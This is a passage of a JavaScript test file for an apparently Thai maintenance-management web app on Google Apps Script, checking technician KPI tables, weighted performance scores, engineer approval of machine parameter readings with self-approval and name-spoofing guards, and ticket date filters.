  // ทุกตัวต้องเปิดได้ และต้องมีหัวคอลัมน์ครบเท่าจำนวนช่องในแถว
  ["closed", "ftf", "onTime", "log", "repeat", "pm", "open"].forEach((m) => {
    const d = techDrill(m, "ชล", p, 72);
    assert.ok(d, `techDrill("${m}") ต้องไม่คืน null`);
    assert.ok(d.formula, `${m}: ต้องบอกสูตรที่ใช้ ไม่ใช่โชว์รายการเปล่า ๆ`);
    d.rows.forEach((r) => assert.strictEqual(r.cells.length, d.head.length,
      `${m}: จำนวนช่องในแถวไม่ตรงกับหัวคอลัมน์ — ตารางจะเหลื่อม`));
  });

  // ใบของคนอื่นต้องไม่หลุดเข้ามา
  const closed = techDrill("closed", "ชล", p, 72);
  assert.strictEqual(closed.rows.length, 3);
  assert.ok(!closed.rows.some((r) => r.cells[0] === "P3"), "ใบของช่างคนอื่นต้องไม่อยู่ในนี้");

  // FTF: ตัวหารคือใบที่ถูกตรวจรับ จึงต้องมีแค่ใบเดียวในตาราง และต้องถูกทำเครื่องหมายว่าผิดปกติ
  const ftf = techDrill("ftf", "ชล", p, 72);
  assert.strictEqual(ftf.rows.length, 1);
  assert.strictEqual(ftf.rows[0].bad, true);

  // ซ่อมซ้ำ: ต้องขึ้นเป็น "คู่" ให้เทียบอาการได้ ไม่ใช่รายการใบเดี่ยว
  const rep = techDrill("repeat", "ชล", p, 72);
  assert.ok(rep.head.length === 6 && rep.rows.every((r) => r.cells.length === 6),
    "ต้องเห็นทั้งใบเดิมและใบที่ซ้ำคู่กัน ไม่งั้นตัดสินไม่ได้ว่าอาการเดียวกันไหม");

  // งานค้างดูทั้งระบบ ไม่ใช่เฉพาะช่วงที่เลือก
  const op = techDrill("open", "ชล", p, 72);
  assert.strictEqual(op.rows.length, 1);
  assert.strictEqual(op.rows[0].cells[0], "P9");

  // ชื่อที่ไม่มีอยู่จริงต้องได้ตารางว่าง ไม่ใช่ throw
  assert.strictEqual(techDrill("closed", "ไม่มีคนนี้", p, 72).rows.length, 0);
  assert.strictEqual(techDrill("ไม่มี metric นี้", "ชล", p, 72), null);
}

/* หน้าจอต้องต่อสายครบ — ลืมจุดใดจุดหนึ่งแล้วแท็บจะว่างเปล่าโดยไม่มี error ให้เห็น */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  const idx = fs.readFileSync("gas/index.html", "utf8");
  // ผลงานรายคนย้ายไปอยู่ใต้เมนู KPI แล้ว ไม่ใช่แท็บย่อยของ Dashboard อีกต่อไป
  assert.ok(!app.includes('["tech",'), "ต้องไม่เหลือแท็บย่อยเดิมไว้");
  assert.ok(!idx.includes('id="sub-tech"'), "panel เดิมต้องถูกย้ายออก ไม่ใช่ทิ้งไว้ซ้ำ");
  assert.ok(idx.includes('id="rolePick"'), "ต้องมีช่องเลือกตำแหน่งในหน้า KPI");
  assert.ok(idx.includes('id="tsBody"'), "ต้องมี tbody ให้เขียนแถวลงไป");
  assert.ok(app.includes('openKpiDrill("tech:" + c.dataset.tsm'), "ต้องผูกคลิกที่ตัวเลข");
}

/* ═══ Phase 3: คะแนนรวมถ่วงน้ำหนัก ═══
   คะแนนก้อนเดียวจะถูกเอาไปใช้ตัดสินคน ความผิดพลาดที่นี่จึงราคาแพงกว่าที่อื่นทั้งหมด */
{
  const base = { enough: true, ftfRate: 100, onTimeRate: 100, logRate: 100,
                 repeatRate: 0, pmRate: 100 };

  // ทุกตัวเต็ม = 100 · ซ่อมซ้ำ 0% คือดีที่สุด ไม่ใช่แย่ที่สุด
  assert.strictEqual(techTotal(base, TECH_WEIGHT_DEFAULT).score, 100);

  /* ตัวที่ยิ่งน้อยยิ่งดีต้องกลับด้าน — ถ้าลืมกลับ ช่างที่ซ่อมซ้ำเยอะจะได้คะแนนสูง */
  assert.ok(TECH_INVERTED.includes("repeat"));
  /* น้ำหนักที่ส่งเข้ามาถูก "ผสม" ทับค่าตั้งต้น ไม่ใช่แทนที่ทั้งก้อน —
     ถ้ามีคนลบแถวน้ำหนักออกจากชีต ตัวนั้นต้องไม่หายไปจากคะแนนแบบเงียบ ๆ
     เทสต์ที่อยากวัดตัวเดียวจึงต้องสั่งปิดตัวอื่นด้วย 0 เอง */
  const only = (key, w) => ({ ftf: 0, onTime: 0, log: 0, repeat: 0, pm: 0, [key]: w });
  const r100 = techTotal({ ...base, repeatRate: 100 }, only("repeat", 20));
  assert.strictEqual(r100.score, 0, "ซ่อมซ้ำ 100% ต้องได้ 0 คะแนน ไม่ใช่ 100");

  /* ตัวที่ไม่มีข้อมูลต้องถูกตัดออกจาก *ทั้งเศษและส่วน* ไม่ใช่นับเป็น 0
     ช่างที่เดือนนั้นไม่มีงาน PM ให้ทำ ต้องไม่โดนหักคะแนนจากงานที่ไม่มีใครมอบหมาย */
  const noPm = techTotal({ ...base, pmRate: null }, TECH_WEIGHT_DEFAULT);
  assert.strictEqual(noPm.score, 100, "ไม่มีข้อมูล PM ต้องไม่ลากคะแนนลง");
  assert.strictEqual(noPm.usedWeight,
    TECH_WEIGHT_DEFAULT.ftf + TECH_WEIGHT_DEFAULT.onTime +
    TECH_WEIGHT_DEFAULT.log + TECH_WEIGHT_DEFAULT.repeat,
    "น้ำหนักของตัวที่ไม่มีข้อมูลต้องหายไปจากตัวหารด้วย");
  assert.strictEqual(noPm.parts.length, 4);

  // ถ่วงน้ำหนักจริง ไม่ใช่เฉลี่ยเฉย ๆ
  const w = techTotal({ enough: true, ftfRate: 100, onTimeRate: 0, logRate: null,
                        repeatRate: null, pmRate: null },
                      { ...only("ftf", 75), onTime: 25 });
  assert.strictEqual(w.score, 75, "100×75 + 0×25 ÷ 100 = 75");

  // น้ำหนัก 0 = ไม่เอาตัวนั้นมาคิดเลย (ปิดตัวชี้วัดได้จากชีตโดยไม่ต้องแก้โค้ด)
  const off = techTotal({ ...base, ftfRate: 0 }, { ...only("onTime", 10), ftf: 0 });
  assert.strictEqual(off.score, 100);
  assert.ok(!off.parts.some((x) => x.key === "ftf"));

  // ข้อมูลไม่พอ = ไม่ให้คะแนน ไม่ใช่ให้ 0 (ซึ่งอ่านเหมือน "ทำงานแย่")
  assert.strictEqual(techTotal({ ...base, enough: false }, TECH_WEIGHT_DEFAULT), null);
  // ไม่มีตัวไหนมีข้อมูลเลย ก็ให้คะแนนไม่ได้
  assert.strictEqual(techTotal({ enough: true, ftfRate: null, onTimeRate: null,
    logRate: null, repeatRate: null, pmRate: null }, TECH_WEIGHT_DEFAULT), null);

  // น้ำหนักจากชีตต้องมาแทนค่าตั้งต้นได้จริง
  const t = (id, opt = {}) => ({
    ticket_id: id, machine_name: "Cut Slot2", description: "x", created_at: "2026-09-01T00:00:00Z",
    completed_at: "2026-09-01T04:00:00Z", status: STATUS.DONE, cost: 0, reject_count: 0,
    repair_minutes: 60, started_at: "", repair_action: "ทำแล้ว", technician: "ชล",
    assignee: "", vendor: "", pr_no: "", verification_status: "ผ่าน", ...opt });
  sandbox.setMachines([{ name: "Cut Slot2", group: "เครื่องจักรหลัก" }]);
  const five = ["A", "B", "C", "D", "E"].map((x) => t(x));
  const scored = techScore(five, { open: [], pmItems: [], weights: only("ftf", 100) })[0];
  assert.strictEqual(scored.total.usedWeight, 100, "ต้องใช้น้ำหนักที่ส่งเข้ามา ไม่ใช่ค่าตั้งต้น");
  assert.strictEqual(scored.total.score, 100);

  // เรียงตามคะแนนก่อน — ตารางต้องเอาคนที่ทำได้ดีขึ้นก่อน ไม่ใช่เรียงตามจำนวนใบ
  const mixed = techScore([
    ...five,
    ...["F", "G", "H", "I", "J", "K"].map((x) =>
      t(x, { technician: "ตั้ม", reject_count: 1 })),
  ], { open: [], pmItems: [] });
  assert.strictEqual(mixed[0].name, "ชล", "คนคะแนนสูงต้องอยู่บนสุด แม้ปิดใบน้อยกว่า");
  assert.ok(mixed[0].total.score > mixed[1].total.score);
}


/* ═══ วิศวกรรับรองค่าพารามิเตอร์ ═══
   เขียนลงชีตของ CMMS เอง ไฟล์ต้นทางต้องไม่ถูกแตะแม้แถวเดียว */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  // ตรึงเวลา "ตอนนี้" ไว้ แต่วันที่ของแถวเก่าต้องฟอร์แมตตามของจริง ไม่งั้นเทียบลำดับไม่ได้
  gas.Utilities = { formatDate: (d, tz, f) => {
    const q = (n) => String(n).padStart(2, "0");
    const day = `${d.getFullYear()}-${q(d.getMonth() + 1)}-${q(d.getDate())}`;
    return f.indexOf("HH") > -1 ? day + " 09:00:00" : day;
  } };
  gas.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
  gas.prop_ = () => "PARAM_FILE";
  gas.cfg_ = (k, d) => d;
  gas.machines_ = () => [{ name: "Extrusion 110", owner: "\u0e0a\u0e48\u0e32\u0e07 Ext" },
                         { name: "UV 2", owner: "\u0e0a\u0e48\u0e32\u0e07 UV" }];
  gas.aliasMap_ = () => ({ "ext3-110": "Extrusion 110", "uv2": "UV 2" });
  gas.team_ = () => [{ name: "\u0e0a\u0e48\u0e32\u0e07\u0e42\u0e1f\u0e23\u0e4c", role: "TECH", station: "\u0e0a\u0e48\u0e32\u0e07 Ext" },
                     { name: "\u0e0a\u0e48\u0e32\u0e07\u0e40\u0e1a\u0e34\u0e23\u0e4c\u0e14", role: "TECH", station: "\u0e0a\u0e48\u0e32\u0e07 UV" }];

  const HEAD = ["Date", "Time", "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23", "\u0e2a\u0e16\u0e32\u0e19\u0e30", "\u0e0a\u0e48\u0e32\u0e07\u0e1c\u0e39\u0e49\u0e1a\u0e31\u0e19\u0e17\u0e36\u0e01", "ZONE 1", "MOLD 8"];
  const DATA = [HEAD,
    ["2026-09-29", 7, "EXT3-110", "\u0e40\u0e14\u0e34\u0e19\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e1c\u0e25\u0e34\u0e15", "\u0e0a\u0e48\u0e32\u0e07\u0e42\u0e1f\u0e23\u0e4c", 198, 0],
    ["2026-09-30", 7, "EXT3-110", "\u0e40\u0e14\u0e34\u0e19\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e1c\u0e25\u0e34\u0e15", "\u0e0a\u0e48\u0e32\u0e07\u0e42\u0e1f\u0e23\u0e4c", 199, 0]];
  const CL = [["\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07", "\u0e1f\u0e2d\u0e23\u0e4c\u0e21", "\u0e23\u0e2b\u0e31\u0e2a\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23", "\u0e01\u0e25\u0e38\u0e48\u0e21", "\u0e1b\u0e49\u0e32\u0e22", "key", "\u0e0a\u0e19\u0e34\u0e14", "std", "\u0e2b\u0e19\u0e48\u0e27\u0e22", "tol"],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Barrel", "ZONE 1", "ZONE 1", "num", 200, "\u00b0C", 5],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Mold", "MOLD 8", "MOLD 8", "na", "", "", ""],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Mold", "Pressure", "pressure", "auto", "", "Mpa", ""],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Switch", "Vacuum", "vacuum", "onoff", "", "", ""]];

  const mk = (rows, name) => ({
    getLastRow: () => rows.length, getLastColumn: () => rows[0].length, getName: () => name,
    getDataRange: () => ({ getValues: () => rows.map((r) => r.slice()) }),
    getRange: () => ({ getValues: () => [rows[0].slice()],
                       setValues() { return this; }, setFontWeight() { return this; },
                       setBackground() { return this; } }),
    setFrozenRows() {},
    appendRow: (r) => rows.push(r.slice()),
    rows,
  });
  gas.paramSS_ = () => ({ getName: () => "EXT", getSheetByName: () => null,
                          getSheets: () => [mk(DATA, "Data")] });

  // \u0e0a\u0e35\u0e15\u0e1a\u0e31\u0e19\u0e17\u0e36\u0e01\u0e02\u0e2d\u0e07 CMMS \u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35 \u2014 \u0e15\u0e49\u0e2d\u0e07\u0e2a\u0e23\u0e49\u0e32\u0e07\u0e43\u0e2b\u0e49\u0e15\u0e2d\u0e19\u0e1a\u0e31\u0e19\u0e17\u0e36\u0e01\u0e04\u0e23\u0e31\u0e49\u0e07\u0e41\u0e23\u0e01
  const ok = { sh: null };
  gas.ss_ = () => ({
    getSheetByName: (n) => n === "\u0e40\u0e0a\u0e47\u0e04\u0e25\u0e34\u0e2a\u0e15\u0e4c\u0e1e\u0e32\u0e23\u0e32\u0e21\u0e34\u0e40\u0e15\u0e2d\u0e23\u0e4c" ? mk(CL, n)
            : n === "\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e1e\u0e32\u0e23\u0e32\u0e21\u0e34\u0e40\u0e15\u0e2d\u0e23\u0e4c" ? ok.sh : null,
    insertSheet: (n) => (ok.sh = mk([gas.PARAM_OK_HEAD.slice()], n)),
  });

  const tech = { name: "\u0e0a\u0e48\u0e32\u0e07\u0e42\u0e1f\u0e23\u0e4c", role: "TECH" };
  let who = tech;
  gas.requireAuth_ = () => who;

  /* ══ วิศวกรรับรองค่าที่ช่างลง ══ */
  const lead = { name: "\u0e2b\u0e31\u0e27\u0e2b\u0e19\u0e49\u0e32\u0e0a\u0e48\u0e32\u0e07", role: "LEAD" };
  const r0 = gas.apiParamMachine("t", "EXT3-110", 7);
  assert.strictEqual(r0.approval, null, "\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35\u0e43\u0e04\u0e23\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07 = null \u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48 \u0e1c\u0e48\u0e32\u0e19");
  assert.strictEqual(r0.canApprove, false, "\u0e0a\u0e48\u0e32\u0e07\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49");
  assert.strictEqual(r0.code, "SM-B4-EX-03", "\u0e23\u0e2b\u0e31\u0e2a\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e32\u0e08\u0e32\u0e01\u0e40\u0e0a\u0e47\u0e04\u0e25\u0e34\u0e2a\u0e15\u0e4c");

  assert.throws(() => gas.apiParamApprove("t", "EXT3-110",
    { date: r0.date, round: r0.round, result: "\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e41\u0e25\u0e49\u0e27" }),
    /\u0e2b\u0e31\u0e27\u0e2b\u0e19\u0e49\u0e32\u0e07\u0e32\u0e19\u0e2b\u0e23\u0e37\u0e2d\u0e27\u0e34\u0e28\u0e27\u0e01\u0e23/, "\u0e0a\u0e48\u0e32\u0e07\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e40\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49");

  who = lead;
  assert.throws(() => gas.apiParamApprove("t", "EXT3-110",
    { date: r0.date, round: r0.round, result: "\u0e2d\u0e30\u0e44\u0e23\u0e01\u0e47\u0e44\u0e21\u0e48\u0e23\u0e39\u0e49" }),
    /\u0e1c\u0e25\u0e01\u0e32\u0e23\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07/, "\u0e1c\u0e25\u0e19\u0e2d\u0e01\u0e23\u0e32\u0e22\u0e01\u0e32\u0e23\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19");

  const r1 = gas.apiParamApprove("t", "EXT3-110",
    { date: r0.date, round: r0.round, result: "\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e41\u0e25\u0e49\u0e27", note: "\u0e14\u0e39\u0e2b\u0e19\u0e49\u0e32\u0e07\u0e32\u0e19\u0e41\u0e25\u0e49\u0e27" });
  assert.strictEqual(r1.approval.result, "\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e41\u0e25\u0e49\u0e27");
  assert.strictEqual(r1.approval.by, "\u0e2b\u0e31\u0e27\u0e2b\u0e19\u0e49\u0e32\u0e0a\u0e48\u0e32\u0e07");
  assert.strictEqual(r1.history[0].okResult, "\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e41\u0e25\u0e49\u0e27", "\u0e1b\u0e23\u0e30\u0e27\u0e31\u0e15\u0e34\u0e15\u0e49\u0e2d\u0e07\u0e1e\u0e01\u0e1c\u0e25\u0e01\u0e32\u0e23\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e44\u0e1b\u0e14\u0e49\u0e27\u0e22");
  assert.strictEqual(r1.history[r1.history.length - 1].okResult, "", "\u0e23\u0e2d\u0e1a\u0e2d\u0e37\u0e48\u0e19\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e1e\u0e25\u0e2d\u0e22\u0e44\u0e14\u0e49\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e44\u0e1b\u0e14\u0e49\u0e27\u0e22");

  // \u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e0b\u0e49\u0e33\u0e44\u0e14\u0e49 \u0e41\u0e16\u0e27\u0e43\u0e2b\u0e21\u0e48\u0e17\u0e31\u0e1a \u0e41\u0e16\u0e27\u0e40\u0e01\u0e48\u0e32\u0e22\u0e31\u0e07\u0e2d\u0e22\u0e39\u0e48 (append-only)
  const r2 = gas.apiParamApprove("t", "EXT3-110",
    { date: r0.date, round: r0.round, result: "\u0e15\u0e35\u0e01\u0e25\u0e31\u0e1a\u0e43\u0e2b\u0e49\u0e25\u0e07\u0e43\u0e2b\u0e21\u0e48", note: "\u0e27\u0e31\u0e14\u0e0b\u0e49\u0e33" });
  assert.strictEqual(r2.approval.result, "\u0e15\u0e35\u0e01\u0e25\u0e31\u0e1a\u0e43\u0e2b\u0e49\u0e25\u0e07\u0e43\u0e2b\u0e21\u0e48", "\u0e41\u0e16\u0e27\u0e2b\u0e25\u0e31\u0e07\u0e17\u0e31\u0e1a\u0e41\u0e16\u0e27\u0e01\u0e48\u0e2d\u0e19");
  assert.strictEqual(ok.sh.rows.length, 3, "\u0e15\u0e49\u0e2d\u0e07\u0e15\u0e48\u0e2d\u0e17\u0e49\u0e32\u0e22 \u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e40\u0e02\u0e35\u0e22\u0e19\u0e17\u0e31\u0e1a\u0e41\u0e16\u0e27\u0e40\u0e14\u0e34\u0e21");

  /* \u0e04\u0e19\u0e25\u0e07\u0e04\u0e48\u0e32\u0e01\u0e31\u0e1a\u0e04\u0e19\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e04\u0e19\u0e40\u0e14\u0e35\u0e22\u0e27\u0e01\u0e31\u0e19
     \u0e40\u0e0b\u0e47\u0e19\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e07\u0e32\u0e19\u0e15\u0e31\u0e27\u0e40\u0e2d\u0e07\u0e44\u0e14\u0e49 = \u0e25\u0e32\u0e22\u0e40\u0e0b\u0e47\u0e19\u0e19\u0e31\u0e49\u0e19\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49\u0e41\u0e1b\u0e25\u0e27\u0e48\u0e32\u0e21\u0e35\u0e43\u0e04\u0e23\u0e21\u0e32\u0e15\u0e23\u0e27\u0e08 */
  who = { name: "\u0e0a\u0e48\u0e32\u0e07\u0e42\u0e1f\u0e23\u0e4c", role: "LEAD" };
  assert.throws(() => gas.apiParamApprove("t", "EXT3-110",
    { date: r0.date, round: r0.round, result: "\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e41\u0e25\u0e49\u0e27" }),
    /\u0e04\u0e38\u0e13\u0e40\u0e1b\u0e47\u0e19\u0e04\u0e19\u0e25\u0e07\u0e1a\u0e31\u0e19\u0e17\u0e36\u0e01\u0e40\u0e2d\u0e07/);
  assert.strictEqual(gas.apiParamMachine("t", "EXT3-110", 7).approveSelf, true,
    "\u0e2b\u0e19\u0e49\u0e32\u0e08\u0e2d\u0e15\u0e49\u0e2d\u0e07\u0e23\u0e39\u0e49\u0e27\u0e48\u0e32\u0e04\u0e19\u0e19\u0e35\u0e49\u0e25\u0e07\u0e40\u0e2d\u0e07 \u0e08\u0e30\u0e44\u0e14\u0e49\u0e0b\u0e48\u0e2d\u0e19\u0e1b\u0e38\u0e48\u0e21");
  who = tech;

  /* ชื่อผู้รับรองต้องมาจากคนที่ล็อกอินเท่านั้น
     ถ้ารับชื่อจากหน้าเว็บได้ ลายเซ็นบนแถวนั้นก็คือชื่อที่ใครก็พิมพ์ใส่ได้ */
  who = lead;
  const spoof = gas.apiParamApprove("t", "EXT3-110", { date: r0.date, round: r0.round,
    result: "รับรองแล้ว", by: "คนอื่น", "ผู้รับรอง": "คนอื่น" });
  assert.strictEqual(spoof.approval.by, "หัวหน้าช่าง",
    "ต้องไม่รับชื่อผู้รับรองจากหน้าเว็บ");
  who = tech;

  const app2 = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(fs.readFileSync("gas/index.html", "utf8").includes('id="pdOkMe"'), "แถบรับรองต้องมีช่องผู้รับรอง");
  assert.ok(/\$\("#pdOkMe"\)\.textContent = ME/.test(app2),
    "ชื่อผู้รับรองบนหน้าจอต้องมาจากคนที่ล็อกอิน ไม่ใช่ช่องให้พิมพ์");
  assert.ok(/gsAuth\("apiParamApprove"/.test(app2), "\u0e1b\u0e38\u0e48\u0e21\u0e23\u0e31\u0e1a\u0e23\u0e2d\u0e07\u0e15\u0e49\u0e2d\u0e07\u0e40\u0e23\u0e35\u0e22\u0e01 apiParamApprove");

  /* ══ หน้าพารามิเตอร์เป็นแดชบอร์ดอ่านอย่างเดียว ══
     ช่างกรอกที่ Google Form ระบบอ่านมาแสดง
     เคยทำปุ่มกรอกในระบบไว้รอบหนึ่งแล้วถอดออก เทสต์ชุดนี้กันไม่ให้มันกลับมาเงียบ ๆ */
  const app = fs.readFileSync("gas/app.html", "utf8");
  const idx = fs.readFileSync("gas/index.html", "utf8");
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  assert.ok(!/function apiParamSave/.test(code), "ต้องไม่มี API บันทึกพารามิเตอร์");
  assert.ok(!/apiParamSave/.test(app), "หน้าเว็บต้องไม่เรียกบันทึก");
  assert.ok(!idx.includes('id="pdSave"'), "ต้องไม่มีปุ่มบันทึกบนหน้าจอ");
  assert.ok(idx.includes('id="pdFormLink"'), "ต้องมีลิงก์ไปฟอร์มแทน");
  /* ปุ่มที่ไม่ได้ใส่ style="background:..." ต้องไม่กลายเป็นตัวหนังสือขาวบนพื้นโปร่งใส
     เคยเจอมาแล้วกับปุ่มบันทึกและปุ่มรับรอง — มองไม่เห็นเลยและไม่มี error ให้จับ */
  const css = fs.readFileSync("gas/styles.html", "utf8");
  const i0 = css.indexOf("\n.btn {"), i1 = css.indexOf("}", i0);
  assert.ok(i0 > -1 && /background:\s*(?!transparent|none)\S/.test(css.slice(i0, i1)), ".btn ต้องมีสีพื้นตั้งต้น");
}


/* ═══ ตัวเลขบนชิปต้องเปลี่ยนตามช่วงเวลาที่เลือก ═══
   เดิมชิปนับจากใบทั้งระบบ เลือก "เดือนนี้" แล้วชิปยังขึ้น 340 แต่ตารางมีแถวเดียว */
{
  const T = [
    { ticket_id: "A1", created_at: "2026-10-02T03:00:00Z", status: STATUS.DONE,
      priority: "\u0e1b\u0e01\u0e15\u0e34", machine_name: "Powder mill", description: "", reporter: "", assignee: "" },
    { ticket_id: "A2", created_at: "2026-10-02T04:00:00Z", status: STATUS.WAIT,
      priority: "\u0e27\u0e34\u0e01\u0e24\u0e15", machine_name: "UV 2", description: "", reporter: "", assignee: "" },
    { ticket_id: "B1", created_at: "2026-09-15T03:00:00Z", status: STATUS.WAIT,
      priority: "\u0e1b\u0e01\u0e15\u0e34", machine_name: "Powder mill", description: "", reporter: "", assignee: "" },
    { ticket_id: "B2", created_at: "2026-08-01T03:00:00Z", status: STATUS.DONE,
      priority: "\u0e1b\u0e01\u0e15\u0e34", machine_name: "XPE 1", description: "", reporter: "", assignee: "" },
  ];
  const n = (f) => ticketScope(T, f).length;

  assert.strictEqual(n({}), 4, "\u0e44\u0e21\u0e48\u0e43\u0e2a\u0e48\u0e15\u0e31\u0e27\u0e01\u0e23\u0e2d\u0e07 = \u0e17\u0e31\u0e49\u0e07\u0e2b\u0e21\u0e14");
  assert.strictEqual(n({ from: "2026-10-01", to: "2026-10-03" }), 2,
    "\u0e15\u0e31\u0e27\u0e40\u0e25\u0e02\u0e1a\u0e19\u0e0a\u0e34\u0e1b\u0e15\u0e49\u0e2d\u0e07\u0e2b\u0e14\u0e15\u0e32\u0e21\u0e0a\u0e48\u0e27\u0e07\u0e27\u0e31\u0e19\u0e17\u0e35\u0e48");
  assert.strictEqual(n({ from: "2026-10-01" }), 2);
  assert.strictEqual(n({ to: "2026-08-31" }), 1);
  assert.strictEqual(n({ pri: "\u0e27\u0e34\u0e01\u0e24\u0e15" }), 1, "\u0e15\u0e31\u0e27\u0e01\u0e23\u0e2d\u0e07\u0e04\u0e27\u0e32\u0e21\u0e2a\u0e33\u0e04\u0e31\u0e0d\u0e01\u0e47\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e35\u0e1c\u0e25");
  assert.strictEqual(n({ q: "powder" }), 2, "\u0e04\u0e49\u0e19\u0e2b\u0e32\u0e01\u0e47\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e35\u0e1c\u0e25 \u0e41\u0e25\u0e30\u0e44\u0e21\u0e48\u0e2a\u0e19\u0e15\u0e31\u0e27\u0e1e\u0e34\u0e21\u0e1e\u0e4c");
  assert.strictEqual(n({ from: "2026-10-01", to: "2026-10-03", q: "powder" }), 1,
    "\u0e2b\u0e25\u0e32\u0e22\u0e15\u0e31\u0e27\u0e01\u0e23\u0e2d\u0e07\u0e15\u0e49\u0e2d\u0e07\u0e17\u0e33\u0e07\u0e32\u0e19\u0e1e\u0e23\u0e49\u0e2d\u0e21\u0e01\u0e31\u0e19");

  /* \u0e2a\u0e16\u0e32\u0e19\u0e30\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e2d\u0e22\u0e39\u0e48\u0e43\u0e19\u0e15\u0e31\u0e27\u0e01\u0e23\u0e2d\u0e07\u0e19\u0e35\u0e49 \u2014 \u0e44\u0e21\u0e48\u0e07\u0e31\u0e49\u0e19\u0e0a\u0e34\u0e1b "\u0e23\u0e2d\u0e0b\u0e48\u0e2d\u0e21" \u0e08\u0e30\u0e19\u0e31\u0e1a\u0e40\u0e09\u0e1e\u0e32\u0e30\u0e23\u0e2d\u0e0b\u0e48\u0e2d\u0e21\u0e02\u0e2d\u0e07\u0e15\u0e31\u0e27\u0e40\u0e2d\u0e07 */
  const inMonth = ticketScope(T, { from: "2026-10-01", to: "2026-10-03" });
  assert.strictEqual(inMonth.filter((t) => t.status === STATUS.WAIT).length, 1);
  assert.strictEqual(inMonth.filter((t) => t.status === STATUS.DONE).length, 1);
}


/* ═══ เช็คชีตประจำวัน — ไฟล์คำตอบของจริง ═══
   5 ชีต หัวคอลัมน์ซ้ำ คำตอบสองระบบปนกัน ไม่มีคอลัมน์ผู้ตรวจ วันที่ผลิตพัง */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Logger = { log: () => {} };
  gas.Utilities = { formatDate: (d) => {
    const q = (n) => String(n).padStart(2, "0");
    return `${d.getFullYear()}-${q(d.getMonth() + 1)}-${q(d.getDate())}`;
  } };
  gas.prop_ = (k) => (k === "CHECK_SHEET_ID" ? "CHECK_FILE" : "");
  gas.cfg_ = (k, d) => d;
  gas.requireAuth_ = () => ({ name: "\u0e2b\u0e31\u0e27\u0e2b\u0e19\u0e49\u0e32\u0e0a\u0e48\u0e32\u0e07", role: "LEAD" });
  gas.aliasMap_ = () => ({
    "sloted machine #2": "Sloted 2",
    "extrusion machine #3 - 110": "Extrusion 110",
    "extrusion machine #3": "Extrusion 110",
  });
  gas.machines_ = () => [
    { name: "Sloted 2", code: "SL2", group: "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23\u0e2b\u0e25\u0e31\u0e01", location: "" },
    { name: "Extrusion 110", code: "EX3", group: "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23\u0e2b\u0e25\u0e31\u0e01", location: "" },
    { name: "XPE 1", code: "XP1", group: "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23\u0e2b\u0e25\u0e31\u0e01", location: "" },
  ];

  const T1 = new Date(2026, 9, 2, 8, 10);   // 2026-10-02 \u0e40\u0e0a\u0e49\u0e32
  const T2 = new Date(2026, 9, 2, 20, 5);   // \u0e27\u0e31\u0e19\u0e40\u0e14\u0e35\u0e22\u0e27\u0e01\u0e31\u0e19 \u0e23\u0e2d\u0e1a\u0e14\u0e36\u0e01
  const T0 = new Date(2026, 9, 1, 9, 0);

